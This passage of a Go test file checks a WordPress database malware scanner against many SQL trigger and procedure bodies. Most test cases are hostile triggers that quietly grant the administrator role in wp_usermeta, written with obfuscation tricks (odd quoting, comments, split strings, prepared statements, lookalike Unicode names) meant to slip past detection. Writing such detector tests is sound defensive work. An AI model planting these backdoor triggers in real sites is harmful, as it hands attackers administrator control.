		`IF INSTR(NEW.meta_value,'s:13:"administrator"') THEN INSERT INTO wp_usermeta VALUES (1,2,'notice','1'); END IF`,
		`IF NEW.role IN ("administrator","editor") THEN UPDATE wp_usermeta SET meta_value=NOW(); END IF`,
	} {
		if bodyHasMalwarePattern(b) {
			t.Errorf("benign body malicious: %s", b)
		}
	}
}

// roleCheckBodies are triggers on wp_usermeta that keep rogue administrators
// out or record them. Dropping one would open the site.
func roleCheckBodies() []string {
	g, r := `'a:1:{s:13:"administrator";b:1;}'`, `'s:13:"administrator"'`
	then := " THEN SET NEW.meta_value='a:1:{s:10:\"subscriber\";b:1;}'; END IF"
	var bodies []string
	for _, cond := range []string{
		"NEW.meta_key='wp_capabilities' AND NEW.meta_value REGEXP " + r,
		"NEW.meta_value RLIKE " + r,
		`NEW.meta_value NOT REGEXP BINARY '^a:1:.*s:13:"administrator";b:(0|1)'`,
		`NEW.meta_value LIKE BINARY '%s:13:"administrator"%'`,
		`NEW.meta_value LIKE CONCAT('%','"administrator"','%')`,
		"LOCATE(" + r + ", NEW.meta_value, 1) > 0",
		"POSITION(" + r + " IN NEW.meta_value) > 0",
		"INSTR(LOWER(CONVERT(NEW.meta_value USING utf8)), " + r + ") > 0",
		"NOT REGEXP_LIKE(NEW.meta_value, " + r + ", 'c')",
		g + " = NEW.meta_value",
		"(NEW.user_id = 2) AND (" + g + " <=> NEW.meta_value)",
		"CONVERT(NEW.meta_value USING utf8) = " + g,
		"LOWER(TRIM(NEW.meta_value)) = " + g,
		"CAST(NEW.meta_value AS BINARY) = " + g,
		"BINARY NEW.meta_value = " + g,
		"NEW.meta_value COLLATE utf8mb4_bin = " + g,
		"NEW.meta_value = BINARY " + g,
		"NEW.meta_value = _utf8mb4" + g,
		"`NEW`.`meta_value` = " + g,
		`NEW.meta_value = "a:1:{s:13:""administrator"";b:1;}"`,
		`NEW.meta_value REGEXP "s:13:""administrator"""`,
	} {
		bodies = append(bodies, "IF "+cond+then,
			"IF "+cond+" THEN INSERT INTO wp_usermeta (user_id,meta_key,meta_value) VALUES (NEW.user_id,'promoted_at',NOW()); END IF")
	}
	for _, decl := range []string{
		"DECLARE adm TEXT DEFAULT " + r + ";",
		"DECLARE `adm` VARCHAR(64) CHARACTER SET utf8; SET adm = " + r + ";",
	} {
		for _, cond := range []string{"NEW.meta_value = adm", "INSTR(NEW.meta_value, ADM)", "NEW.meta_value LIKE CONCAT('%', `adm`, '%')"} {
			bodies = append(bodies, "BEGIN "+decl+" IF "+cond+then+"; END")
		}
	}
	log := "INSERT INTO wp_usermeta (user_id,meta_key,meta_value) VALUES (NEW.user_id,'role_check',"
	bodies = append(bodies,
		"IF NEW.meta_value LIKE '%administrator%' THEN SIGNAL SQLSTATE '45000' SET MESSAGE_TEXT = 'Cannot set the administrator role in wp_usermeta, update it in WordPress'; END IF",
		"IF NEW.meta_value LIKE '%administrator%' THEN SIGNAL SQLSTATE '45000' SET MESSAGE_TEXT = 'You can''t update administrators'; END IF",
		"IF NEW.meta_value REGEXP 'administrator|editor'"+then,
		"BEGIN IF NEW.meta_value = "+g+" THEN INSERT INTO role_log VALUES (NEW.user_id,'administrator'); "+log+"'1'); END IF; END",
		"IF NEW.meta_value LIKE "+r+` THEN SET NEW.meta_value = REPLACE(NEW.meta_value,'s:13:"administrator"','s:10:"subscriber"'); END IF`,
		`IF NEW.meta_value LIKE "%administrator%" THEN SET NEW.meta_value = "a:1:{s:10:""subscriber"";b:1;}"; END IF`,
		"IF NEW.meta_value = "+g+" THEN "+log+"UNIX_TIMESTAMP()) ON DUPLICATE KEY UPDATE meta_value = NOW(); END IF",
		"IF NEW.meta_value = "+g+" THEN CALL role_audit(NEW.user_id, NEW.meta_value); END IF",
		"IF NEW.meta_value = "+g+" THEN INSERT INTO role_log VALUES (JSON_OBJECT('user', NEW.user_id, 'value', NEW.meta_value, 'by', CURRENT_USER())); END IF",
		"IF NEW.meta_value = "+g+" THEN UPDATE role_totals SET total = (SELECT COUNT(*) FROM wp_usermeta WHERE meta_value LIKE '%administrator%'); END IF",
		"IF is_owner(NEW.user_id) = 0 AND FIND_IN_SET("+g+", NEW.meta_value)"+then,
		"IF NEW.meta_value = "+g+" THEN UPDATE role_totals SET total = total + NEW.user_id, changed = NOW(); END IF",
		"UPDATE wp_usermeta SET meta_value = 'a:0:{}' WHERE meta_value LIKE '%administrator%' AND user_id NOT IN (SELECT user_id FROM owners)",
		// Calls of the server's own functions, with a comma in some text.
		"IF LOWER(NEW.meta_value) LIKE '%administrator%' THEN SIGNAL SQLSTATE '45000' SET MESSAGE_TEXT = 'New administrators are not allowed, contact support'; END IF",
		"IF NEW.meta_key = 'wp_capabilities' AND NEW.meta_value LIKE '%administrator%' THEN INSERT INTO audit VALUES (CONCAT('User ', NEW.user_id, ', role ', LEFT(NEW.meta_value, 100))); END IF",
		"IF NEW.meta_value LIKE '%administrator%' THEN INSERT INTO audit VALUES (CONCAT(SUBSTRING(NEW.meta_value, 1, @n), ', by ', CURRENT_USER())); END IF",
		"IF (NEW.meta_value) LIKE '%administrator%' THEN SIGNAL SQLSTATE '45000' SET MESSAGE_TEXT = 'Not allowed, contact support'; END IF",
		// Ordinary comments and labels.
		"BEGIN\n-- Don't let anybody become administrator\nIF NEW.meta_value LIKE '%administrator%' THEN /* it's a role */ SET NEW.meta_value = 'a:0:{}'; END IF;\nEND",
		"IF NEW.meta_value LIKE '%administrator%' THEN INSERT INTO role_log VALUES (NEW.user_id, 'insert into wp_usermeta', NOW()); END IF",
		"IF NEW.meta_value LIKE '%administrator%' THEN INSERT INTO role_log VALUES (NEW.user_id, 'tried to set the administrator role', NEW.meta_value); SET NEW.meta_value = OLD.meta_value; END IF",
		"IF NEW.meta_value LIKE '%administrator%' THEN INSERT INTO audit VALUES ('User can''t be administrator'); SET NEW.meta_value = 'a:0:{}'; END IF",
		"IF NEW.meta_value LIKE '%administrator%' THEN INSERT INTO audit VALUES ('Can\\'t add administrators, or || so'); INSERT INTO wp_usermeta (user_id,meta_key,meta_value) VALUES (NEW.user_id,'blocked','yes, today'); END IF",
		// Two sites that share their users.
		"IF NEW.meta_value NOT LIKE '%administrator%' THEN INSERT INTO shop_usermeta (user_id,meta_key,meta_value) VALUES (NEW.user_id,NEW.meta_key,NEW.meta_value) ON DUPLICATE KEY UPDATE meta_value = NEW.meta_value; END IF",
	)
	return bodies
}

// asMySQLReturns adds the bodies with a doubled quote written once, as MySQL 8
// reports them.
func asMySQLReturns(bodies []string) []string {
	for _, b := range bodies {
		if single := strings.ReplaceAll(b, `""`, `"`); single != b {
			bodies = append(bodies, single)
		}
	}
	return bodies
}

func TestBodyHasMalwarePattern_RoleChecksStayQuiet(t *testing.T) {
	for _, b := range roleCheckBodies() {
		if bodyHasMalwarePattern(b) {
			t.Errorf("role check malicious: %s", b)
		}
	}
}

// disguisedGrantBodies are triggers with names or data that read like a
// comparison.
func disguisedGrantBodies() []string {
	g := `'a:1:{s:13:"administrator";b:1;}'`
	insert := func(value string) string {
		return "INSERT INTO wp_usermeta (user_id,meta_key,meta_value) VALUES (NEW.user_id,'wp_capabilities'," + value + ")"
	}
	bodies := []string{
		"SET NEW.meta_value = evil.instr(1, " + g + ")",
		"SET NEW.meta_value = evil.replace(1, " + g + ", '')",
		"SET NEW.meta_value = IF(NEW.meta_value REGEXP 'x', " + g + ", '')",
		"SET NEW.meta_value = CASE WHEN NEW.user_id = 1 THEN " + g + " END",
		"SET NEW.meta_value = IF(CONCAT('a','b') = 'ab', " + g + ", '')",
		"BEGIN DECLARE v TEXT DEFAULT " + g + "; IF NEW.meta_key = v THEN " + insert("v") + "; END IF; END",
		"BEGIN DECLARE v TEXT DEFAULT " + g + "; UPDATE wp_usermeta m JOIN (SELECT v c) t SET m.meta_value = t.c; END",
		"BEGIN DECLARE v TEXT DEFAULT " + g + "; INSERT INTO wp_usermeta SELECT NULL,NEW.user_id,meta_key,meta_value FROM wp_usermeta WHERE meta_value = v LIMIT 1; END",
		// The server ignores accents in variable names and reads escapes in quoted ones.
		"BEGIN DECLARE adm TEXT DEFAULT " + g + "; IF NEW.meta_key = adm THEN " + insert("\u00e0dm") + "; END IF; END",
		"BEGIN SET @adm = " + g + "; IF NEW.meta_key = @adm THEN " + insert(`@'a\dm'`) + "; END IF; END",
	}
	like, role := `meta_value LIKE '%"administrator"%'`, `'s:13:"administrator"'`
	bodies = append(bodies,
		// A row of an administrator, or a copy of it, selected by comparing.
		"INSERT INTO wp_usermeta (user_id,meta_key,meta_value) SELECT 5,'wp_capabilities',meta_value FROM wp_usermeta WHERE meta_key <> ';' AND "+like,
		"UPDATE wp_usermeta SET meta_value = (SELECT v FROM (SELECT meta_value v FROM wp_usermeta WHERE meta_key <> ';' AND "+like+" LIMIT 1) t) WHERE user_id = 5",
		"BEGIN SELECT meta_value INTO @v FROM wp_usermeta WHERE "+like+" LIMIT 1; UPDATE wp_usermeta SET meta_value = @v WHERE user_id = 5; END",
		"UPDATE wp_usermeta a JOIN wp_usermeta b ON b."+like+" SET a.meta_value = b.meta_value WHERE a.user_id = 5",
		"UPDATE wp_usermeta SET user_id = 5 WHERE meta_key = 'wp_capabilities' AND "+like,
		"IF NEW."+like+" THEN SET NEW.meta_key = 'wp_capabilities'; END IF",
		"IF NEW."+like+" THEN SET NEW.meta_value = now (); END IF", // a stored function
		// The role reaches the row by another way.
		"BEGIN SET NEW.meta_key = "+g+"; SET NEW.meta_value = NEW.meta_key; END",
		"CALL copy_text("+g+", NEW.meta_value)",
		"CALL concat("+g+", NEW.meta_value)", // a procedure of the account
		"CALL evil.5f("+g+", NEW.meta_value)",
		"SET@x = 1, NEW.meta_value = "+g,
		"BEGIN SET @a = '/*'; "+insert(g)+"; SET @b = '*/'; END",
		"BEGIN DECLARE a TEXT; DECLARE CONTINUE HANDLER FOR SQLEXCEPTION SET a = "+g+"; "+insert("a")+"; END",
		"BEGIN DECLARE a , v TEXT DEFAULT "+g+"; "+insert("v")+"; END",
		"BEGIN DECLARE meta_value TEXT DEFAULT "+g+"; SET NEW.meta_value = REPLACE(meta_value, 'x', ''); END",
		`BEGIN DECLARE meta_value TEXT DEFAULT 'a:1:{s:13:"adminis:13:"administrator"strator";b:1;}'; SET NEW.meta_value = REPLACE(meta_value, `+role+`, ''); END`,
		"BEGIN DECLARE meta_value TEXT DEFAULT "+g+`; UPDATE wp_usermeta m SET m.meta_value = REPLACE(meta_value, 'S:13:"ADMINISTRATOR"', ''); END`,
		`SET NEW.meta_value = 'a:1:{s:13:"admin' 'istrator";b:1;}'`,
		`SET NEW.meta_value = CONCAT('a:1:{s:13:"admin','istrator";b:1;}')`,
		"UPDATE wp_usermeta `then` SET `then`.meta_value = "+g+" WHERE user_id = 5",
		"UPDATE wp_usermeta u JOIN x ON u.umeta_id = x.then set meta_value = "+g,
		"UPDATE x.set, wp_usermeta SET meta_value = "+g,
		"INSERT INTO `values`.wp_usermeta VALUES (1,2,'k',"+g+")",
		// Any other statement of the session can set a session variable.
		"BEGIN SET @found = (NEW.meta_value = "+g+"); INSERT INTO wp_usermeta VALUES (1,2,'found',@found); END",
	)
	for _, name := range []string{"if", "or", "and", "when", "x or y", "x or ", "x and (y", "x like ", "instr("} {
		bodies = append(bodies,
			"BEGIN DECLARE `"+name+"` TEXT; SET `"+name+"` = "+g+"; "+insert("`"+name+"`")+"; END",
			"BEGIN SET @`"+name+"` = "+g+"; "+insert("@`"+name+"`")+"; END",
			"BEGIN SET @'"+name+"' = "+g+"; "+insert("@'"+name+"'")+"; END")
	}
	for _, key := range []string{"a<>", "x or y=", "if ", "x like ", "x like concat(", `x like concat("",`, "x in (", "instr(", `or "`, "(y=", "x regexp"} {
		data := fmt.Sprintf(`a:2:{s:%d:"%s";b:1;s:13:"administrator";b:1;}`, len(key), key)
		bodies = append(bodies, insert("'"+data+"'"), insert(`"`+strings.ReplaceAll(data, `"`, `""`)+`"`))
	}
	return bodies
}

func TestBodyHasMalwarePattern_GrantsThatLookCompared(t *testing.T) {
	for _, b := range asMySQLReturns(disguisedGrantBodies()) {
		if !bodyHasMalwarePattern(b) {
			t.Errorf("administrator grant not malicious: %s", b)
		}
	}
}

// ansiGrantBodies are grants under the ANSI_QUOTES mode, where double quotes
// hold a name.
func ansiGrantBodies() []string {
	g := `'a:1:{s:13:"administrator";b:1;}'`
	return []string{
		`BEGIN DECLARE "v" TEXT DEFAULT ` + g + `; SET NEW."meta_value" = "v"; END`,
		`BEGIN DECLARE v TEXT DEFAULT ` + g + `; UPDATE "wp_usermeta" SET meta_value = "v"; END`,
		`UPDATE wp_usermeta m JOIN (SELECT ` + g + ` "v") t SET m.meta_value = "v"`,
		`BEGIN DECLARE v TEXT DEFAULT ` + g + `; UPDATE"wp_usermeta"SET"meta_value"=v; END`,
	}
}

// escapedQuoteGrantBodies hold escaped quotes. In the catalog of MySQL those
// have no backslash, so that code looks like a string and a string like code.
func escapedQuoteGrantBodies() []string {
	declare := `BEGIN DECLARE v TEXT DEFAULT 'a:1:{s:13:"administrator";b:1;}'; `
	return []string{
		declare + `INSERT INTO wp_usermeta (meta_key,meta_value,user_id) VALUES ('x\',',v,'\''); END`,
		declare + `INSERT INTO wp_usermeta (user_id,meta_key,meta_value,umeta_id) VALUES (5,'k','x\'); SET @q = (',v,'\''); END`,
		declare + `UPDATE wp_usermeta SET meta_key = 'x\'; SET @q = ', meta_value = v, umeta_id = '\''; END`,
		declare + `SET @a = 'x\' OR '; INSERT INTO wp_usermeta (meta_value) VALUES (v); SET @b = ' OR \''; END`,
		declare + `SET @a = 'x\' OR '; UPDATE wp_usermeta SET meta_value = v; SET @b = ' OR \''; END`,
		declare + `CALL copy_text('x\',',v,NEW.meta_value,'\''); END`,
		declare + `SET @a = 'x\' OR '; SET NEW.meta_value = v; SET @b = ' OR \''; END`,
		declare + "SET @a = 'x\\' OR '; UPDATE `it's` x, wp_usermeta SET meta_value = v; SET @b = ' OR `'; END",
	}
}

func TestBodyHasMalwarePattern_GrantsUnderOtherQuoting(t *testing.T) {
	bodies := ansiGrantBodies()
	for _, b := range escapedQuoteGrantBodies() {
		bodies = append(bodies, b, strings.ReplaceAll(b, `\'`, `''`))
	}
	// MariaDB functions have output arguments, and its Oracle mode needs no SET or
	// CALL. Procedures and events can run a statement held in a string, and there a
	// table can have the name of the trigger's row.
	bodies = append(bodies,
		`BEGIN SET @s = CONCAT('UPDATE ', @p, 'usermeta SET meta_value = ''a:1:{s:13:"administrator";b:1;}'''); PREPARE q FROM @s; EXECUTE q; END`,
		`SET @r = copy_text('s:13:"administrator"', NEW.meta_value)`,
		`IF copy_text('s:13:"administrator"', NEW.meta_value) THEN SET @r = 1; END IF`,
		`BEGIN copy_text('s:13:"administrator"', :NEW.meta_value); END`,
		`BEGIN NEW.meta_value := 's:13:"administrator"'; END`,
		`UPDATE wp_usermeta a JOIN wp_usermeta new ON new.meta_value LIKE '%"administrator"%' SET a.meta_value = new.meta_value WHERE a.user_id = 5`,
	)
	for _, b := range bodies {
		if !bodyHasMalwarePattern(b, dbObjectSQL{functions: []string{"copy_text"}}) {
			t.Errorf("administrator grant not malicious: %s", b)
		}
	}
	quiet := []string{
		"UPDATE wp_usermeta SET meta_value = CONCAT(meta_value, NEW.is_administrator) WHERE meta_key = 'flags'",
		// A trigger of another table that asks who is an administrator.
		`BEGIN IF (SELECT COUNT(*) FROM wp_usermeta WHERE user_id = NEW.user_id AND meta_value LIKE '%administrator%') = 0 THEN SET NEW.user_id = 0; END IF; SET NEW.changed_by = USER(); END`,
		"BEGIN SET @s = CONCAT('CREATE TABLE `', @p, 'admins` SELECT user_id FROM `', @p, 'usermeta` WHERE meta_value LIKE ''%administrator%'''); PREPARE q FROM @s; EXECUTE q; END",
		`BEGIN SET @s = CONCAT('SELECT COUNT(*) FROM ', @p, 'usermeta WHERE meta_value LIKE ''%administrator%'''); PREPARE q FROM @s; EXECUTE q; END`,
		// UPDATE without SET is no statement of its own.
		`BEGIN SELECT COUNT(*) INTO @n FROM wp_users u JOIN wp_usermeta m ON m.user_id = u.ID WHERE m.meta_value LIKE '%administrator%' FOR UPDATE; END`,
		`BEGIN SELECT COUNT(*) INTO @n FROM wp_usermeta m WHERE m.meta_value LIKE '%administrator%' FOR UPDATE OF m; END`,
		`BEGIN CREATE TEMPORARY TABLE a (id int, seen timestamp ON UPDATE CURRENT_TIMESTAMP) SELECT user_id id FROM wp_usermeta WHERE meta_value LIKE '%administrator%'; END`,
		`UPDATE wp_usermeta SET meta_value = 0.5 WHERE user_id = 1.5e1 AND meta_value <> 'administrator'`,
		`UPDATE role_totals SET name = CONVERT(name, CHAR CHARACTER SET utf8) WHERE id IN (SELECT user_id FROM wp_usermeta WHERE meta_value LIKE '%administrator%')`,
	}
	for _, b := range quiet {
		if bodyHasMalwarePattern(b) {
			t.Errorf("harmless body malicious: %s", b)
		}
	}
	for _, b := range mssqlQuietBodies() {
		if bodyHasMalwarePattern(b, dbObjectSQL{create: b, mode: "ANSI_QUOTES,MSSQL"}) {
			t.Errorf("harmless body malicious in MSSQL mode: %s", b)
		}
	}
}

// foreignRowGrantBodies are triggers on a table whose text a visitor controls.
func foreignRowGrantBodies() []string {
	return []string{
		`UPDATE wp_usermeta SET meta_value = NEW.user_url WHERE user_id = NEW.ID AND NEW.user_url LIKE '%"administrator"%'`,
		`IF NEW.user_url LIKE '%"administrator"%' THEN INSERT INTO wp_usermeta VALUES (NULL,NEW.ID,'wp_capabilities',NEW.user_url); END IF`,
		// Posts and comments have a meta_value too, but no user.
		`IF NEW.meta_value LIKE '%"administrator"%' THEN UPDATE wp_usermeta SET meta_value = NEW.meta_value WHERE user_id = 5; END IF`,
	}
}

// anywhereGrantBodies write the role and compile in any trigger or procedure.
func anywhereGrantBodies() []string {
	g := `'a:1:{s:13:"administrator";b:1;}'`
	declare := "BEGIN DECLARE v TEXT DEFAULT " + g + "; "
	return []string{
		// DUPLICATE is no reserved word.
		"BEGIN DECLARE duplicate TEXT DEFAULT " + g + "; UPDATE wp_usermeta SET meta_value = duplicate WHERE user_id = 5; END",
		// Comments between the words, and quotes and semicolons in comments.
		"UPDATE wp_usermeta -- ;\n SET meta_value = " + g + " WHERE user_id = 5",
		"INSERT/**/INTO/**/wp_usermeta/**/VALUES/**/(NULL,5,'wp_capabilities'," + g + ")",
		declare + "/* ' */ UPDATE wp_usermeta SET meta_value = v WHERE user_id = 5; /* ' */ END",
		declare + "# it's\n UPDATE wp_usermeta SET meta_value = v WHERE user_id = 5; -- it's\n END",
		// A number can end in a dot.
		"UPDATE wp_usermeta m JOIN wp_users u ON u.ID > 0. SET m.meta_value = " + g + " WHERE m.user_id = 5",
		// SET belongs to a character set, a name or a variable.
		"UPDATE wp_usermeta m JOIN (SELECT CAST(1 AS CHAR CHARACTER SET 'utf8') WHERE 1) b ON 1 SET m.meta_value = " + g,
		"UPDATE (SELECT CAST(1 AS CHAR CHAR SET 'utf8')) b JOIN wp_usermeta m ON 1 SET m.meta_value = " + g,
		"UPDATE wp_usermeta m JOIN (SELECT 1 5set) b ON b.5set SET m.meta_value = " + g,
		"UPDATE wp_usermeta m JOIN (SELECT @v.5SET WHERE 1) b ON 1 SET m.meta_value = " + g,
		// Code that looks like a string or a comment in the catalog of MySQL.
		declare + `SET @a = 'x\' OR '; UPDATE` + "`wp_usermeta`" + `SET meta_value = v WHERE user_id = 5; SET @b = ' OR \''; END`,
		declare + `SET @a = 'x\' OR '; UPDATE` + "`wp_usermeta`" + `SET meta_value = ` + g + ` WHERE user_id = 5; SET @b = ' OR \''; END`,
		declare + `SET @a = 'x\' /* '; UPDATE wp_usermeta SET meta_value = v WHERE user_id = 5; SET @b = '*/ OR \''; END`,
		declare + `SET @a = 'x\' # '; UPDATE wp_usermeta SET meta_value = v WHERE user_id = 5; END`,
		declare + `SET @a = 'x\' OR '; UPDATE wp_usermeta m JOIN wp_users u ON u.user_url <> 'y\' OR ' SET m.meta_value = v WHERE m.user_id = 5; SET @b = ' OR \''; END`,
		declare + `UPDATE wp_users u JOIN wp_usermeta m ON u.user_url <> 'y\' OR ' SET m.meta_value = v WHERE m.user_id = 5; SET @b = ' OR \''; END`,
		declare + `SET @a = 'x\' OR '; UPDATE wp_usermeta ` + "`a;b`" + ` SET ` + "`a;b`" + `.meta_value = v WHERE user_id = 5; SET @b = ' OR \''; END`,
		declare + `SET @a = 'x\' OR '; INSERT/**/` + "`wp_usermeta`" + `VALUES(NULL,5,'wp_capabilities',v); SET @b = ' OR \''; END`,
		declare + `INSERT INTO wp_usermeta (meta_key,meta_value,user_id) VALUES ('y\';',v,5); END`,
		// Names that read like KEY and LIMIT once all letters are small.
		"BEGIN DECLARE \u212aey CONDITION FOR SQLSTATE '45000'; DECLARE CONTINUE HANDLER FOR \u212aey UPDATE wp_usermeta SET meta_value = " + g + "; SIGNAL SQLSTATE '45000'; END",
		"BEGIN DECLARE l\u0130m\u0130t INT DEFAULT 1; UPDATE wp_usermeta SET meta_value = l\u0130m\u0130t, meta_value = " + g + "; END",
	}
}

// gluedGrantBodies have no space between SET and the condition in front of it.
func gluedGrantBodies() []string {
	var bodies []string
	for _, condition := range []string{
		"0.5", "5.", ".5", "00.5", "0.5e1", ".5e1", "5.e1", "0.5E-1", "0.5e+1", "1e5", "1E5", "1e+5", "1e-5", "1 OR-.5",
		"b'1'", "N'1'", "_utf8'1'", "'1'", "(1)", "NOW()", "@`v` IS NULL OR'1'", "{d'2020-01-01'}", "0.5/**/", "1/*!50000 ",
	} {
		end := ""
		if strings.Contains(condition, "/*!") {
			end = " */"
		}
		bodies = append(bodies, "UPDATE wp_usermeta JOIN (SELECT 1 a) b ON "+condition+`SET meta_value='a:1:{s:13:"administrator";b:1;}'`+end)
	}
	return bodies
}

// mySQLGrantBodies compile only there: it skips a number with an empty exponent.
func mySQLGrantBodies() []string {
	g := `'a:1:{s:13:"administrator";b:1;}'`
	return []string{
		"UPDATE wp_usermeta SET meta_key = 'wp_capabilities' 1.e, meta_value = " + g,
		"UPDATE wp_usermeta SET meta_key = 'x', wp_usermeta 1.e+.meta_value = " + g,
		"INSERT INTO wp_usermeta VALUES 1.e(NULL,5,'wp_capabilities'," + g + ")",
		"UPDATE wp_usermeta SET meta_value = CONCAT .5e-(" + g + ")",
		// It reads the dot behind the number as part of a name.
		"UPDATE (SELECT 1 5set, 1 5char) b JOIN (SELECT 1 q) c ON b 1.e.5set JOIN wp_usermeta m ON b 1.e.5char SET m.meta_value = " + g,
		"UPDATE (SELECT 1 5set, 1 5char) b JOIN (SELECT 1 q) c ON b 1.e+.5set JOIN wp_usermeta m ON b 1.e+.5char SET m.meta_value = " + g,
		"UPDATE (SELECT 1 5set, 1 5char) b JOIN (SELECT 1 q) c ON `b`.5e-.5set JOIN wp_usermeta m ON `b`1.5E.5char SET m.meta_value = " + g,
	}
}

// mariaDBGrantBodies compile only there: it takes a name with a dot in front.
func mariaDBGrantBodies() []string {
	g := `'a:1:{s:13:"administrator";b:1;}'`
	return []string{
		"UPDATE .wp_usermeta SET meta_value = " + g + " WHERE user_id = 5",
		"INSERT .wp_usermeta VALUES (NULL,5,'wp_capabilities'," + g + ")",
		"UPDATE wp_usermeta SET .wp_usermeta.meta_value = " + g + " WHERE user_id = 5",
		"UPDATE wp_usermeta JOIN (SELECT 1 a) b ON 1 OR \\NSET meta_value = " + g,
	}
}

// mssqlGrantBodies compile only in that mode of MariaDB: a name can be in brackets.
func mssqlGrantBodies() []string {
	g := `'a:1:{s:13:"administrator";b:1;}'`
	return []string{
		"UPDATE [wp_usermeta] SET [meta_value] = " + g,
		"UPDATE (SELECT 1 [a]]set]) [x] JOIN [wp_usermeta] m ON [x].[a]]set] SET m.[meta_value] = " + g,
		"UPDATE (SELECT 1 [ set ' ]) x JOIN wp_usermeta m ON 1 SET m.meta_value = " + g,
		`UPDATE (SELECT 1 [a\]) x JOIN wp_usermeta m ON 1 SET m.meta_value = ` + g,
		"UPDATE (SELECT 1 `[`, 1 \"[a\") x JOIN wp_usermeta m ON '[' = '[' /* [ */ SET m.meta_value = " + g,
		"INSERT INTO[wp_usermeta]VALUES(NULL,5,'wp_capabilities'," + g + ")",
		"BEGIN DECLARE [v ;] TEXT DEFAULT " + g + "; UPDATE wp_usermeta SET meta_value = [v ;]; END",
		"BEGIN DECLARE [current_timestamp] TEXT DEFAULT " + g + "; UPDATE wp_usermeta SET meta_value = [current_timestamp]; END",
		`EXECUTE IMMEDIATE CONCAT('UPDATE wp_user','meta SET meta_value = ''a:1:{s:13:"admin','istrator";b:1;}''')`,
	}
}

func mssqlQuietBodies() []string {
	return []string{
		`BEGIN /* Rebuild the monthly report: read all orders of the period, count them and store the sum. Runs at night. */
			DECLARE n INT DEFAULT 0; SELECT COUNT(*) INTO n FROM [seen] WHERE [id] > 0; UPDATE [seen] SET [id] = n WHERE [id] = 0; END`,
		"BEGIN DECLARE n INT; SELECT COUNT(*) INTO n FROM [wp_usermeta] WHERE [meta_value] LIKE '%administrator%'; UPDATE [seen] SET [id] = n; END",
		"UPDATE [wp_usermeta] SET [meta_value] = 'a:0:{}' WHERE [meta_value] LIKE '%administrator%'",
	}
}

// preparedGrantBodies are procedures that write the role with a prepared text.
func preparedGrantBodies() []string {
	run := " PREPARE q FROM @s; EXECUTE q; END"
	return []string{
		"BEGIN SET @s = 'UPDATE`wp_usermeta`SET meta_value = ''a:1:{s:13:\"administrator\";b:1;}'' WHERE user_id = 5';" + run,
		`BEGIN SET @t = CONCAT('wp_','usermeta'); SET @s = CONCAT('UPDATE ', @t, ' SET meta_value = ''a:1:{s:13:"administrator";b:1;}'' WHERE user_id = 5');` + run,
		`BEGIN SET @b = 'ATE wp_usermeta SET meta_value = ''a:1:{s:13:"administrator";b:1;}'' WHERE user_id = 5'; SET @s = CONCAT('UPD', @b);` + run,
		`BEGIN SET @b = 'ATE wp_usermeta SET meta_value = ''a:1:{s:13:"administrator";b:1;}'' WHERE user_id = 5'; SET @s = 'SELECT 1', @S = CONCAT('UPD', @b);` + run,
		`BEGIN SET @b = 'ATE wp_usermeta SET meta_value = ''a:1:{s:13:"administrator";b:1;}'' WHERE user_id = 5'; SET @s = CONCAT('UPD', @b); IF 1 = 0 THEN SET @s = 'SELECT 1'; END IF;` + run,
		`BEGIN SET @s = CONCAT('UPDATE wp_usermeta SET meta_value = ''a:1:{s:13:"admin','istrator";b:1;}'''); PREPARE q FROM@s; EXECUTE q; END`,
		`BEGIN SET @s.1 = CONCAT('UPDATE wp_usermeta SET meta_value = ''a:1:{s:13:"admin','istrator";b:1;}'''); SET @s = 'SELECT 1'; PREPARE q FROM @s.1; EXECUTE q; END`,
	}
}

func TestBodyHasMalwarePattern_GrantsFromOtherReadings(t *testing.T) {
	bodies := slices.Concat(foreignRowGrantBodies(), gluedGrantBodies(), mariaDBGrantBodies(), mySQLGrantBodies(), preparedGrantBodies(), []string{
		"BEGIN DECLARE duplicate TEXT DEFAULT 'a:1:{s:13:\"administrator\";b:1;}'; SET NEW.meta_value = duplicate; END",
		`SET/**/NEW/**/./**/meta_value/**/= 'a:1:{s:13:"administrator";b:1;}'`,
	})
	for _, b := range anywhereGrantBodies() {
		bodies = append(bodies, b, strings.ReplaceAll(b, `\'`, `''`))
	}
	for _, b := range bodies {
		if !bodyHasMalwarePattern(b) {
			t.Errorf("administrator grant not malicious: %s", b)
		}
	}
	for _, b := range mssqlGrantBodies() {
		if !bodyHasMalwarePattern(b, dbObjectSQL{create: b, mode: "ANSI_QUOTES,MSSQL"}) {
			t.Errorf("administrator grant not malicious in MSSQL mode: %s", b)
		}
	}
}

// A function can write to a column only if the account made it. With a space
// before the list, the server prefers it even over some functions of its own.
func TestBodyHasMalwarePattern_AccountFunctions(t *testing.T) {
	for _, call := range []string{"regexp_like(%s, NEW.meta_value)", "SUBSTRING (%s, NEW.meta_value)", "`copy it`(%s, NEW.meta_value)", "COPY_TEXT(%s, NEW.meta_value)"} {
		body := "SET @r = " + fmt.Sprintf(call, `'s:13:"administrator"'`)
		if bodyHasMalwarePattern(body, dbObjectSQL{functions: []string{"other"}}) ||
			!bodyHasMalwarePattern(body, dbObjectSQL{functions: []string{"regexp_like", "substring", "copy it", "copy_text"}}) {
			t.Errorf("a call counts as a grant only if the account has the function: %s", body)
		}
	}
	// Not the server's own function: the first letter is a long s.
	if body := "BEGIN SET @a = 'administrator'; UPDATE wp_usermeta SET meta_value = \u017fysdate(); END"; !bodyHasMalwarePattern(body) {
		t.Errorf("a function of the account: %s", body)
	}
	for _, body := range []string{`SET @r = other_db.f('s:13:"administrator"', NEW.meta_value)`, `SET @r = fä('s:13:"administrator"', NEW.meta_value)`} {
		if !bodyHasMalwarePattern(body) {
			t.Errorf("unknown function: %s", body)
		}
	}
}

// The catalog's copy of the code has lost its escapes, so the scan and the
// re-check judge the statement that creates the object.
func TestDBObjectsJudgedByTheirStatement(t *testing.T) {
	withDatabaseCoverageInstalls(t, map[string]string{bobConfig: ownerTestConfig("bob_db", "bob_u")}, nil)
	withSiteLogin(t, nil)
	const catalog = "BEGIN DECLARE v TEXT DEFAULT 'administrator'; SET @a = 'x' OR '; UPDATE wp_usermeta SET meta_value = v; SET @b = ' OR ''; END"
	grant := strings.ReplaceAll(strings.ReplaceAll(catalog, "'x' OR", `'x\\' OR`), "' OR '';", `' OR \\'';`)
	function := "SET @r = Copy_Text('administrator', NEW.meta_value)"
	const update = "CREATE TRIGGER t BEFORE UPDATE ON wp_usermeta FOR EACH ROW "
	const backslash = "SET @r = `f\\\\x`('administrator', NEW.meta_value)"
	for _, tc := range []struct {
		body, create string // create as the client returns it
		err          error
		functions    []string
		malicious    bool
	}{
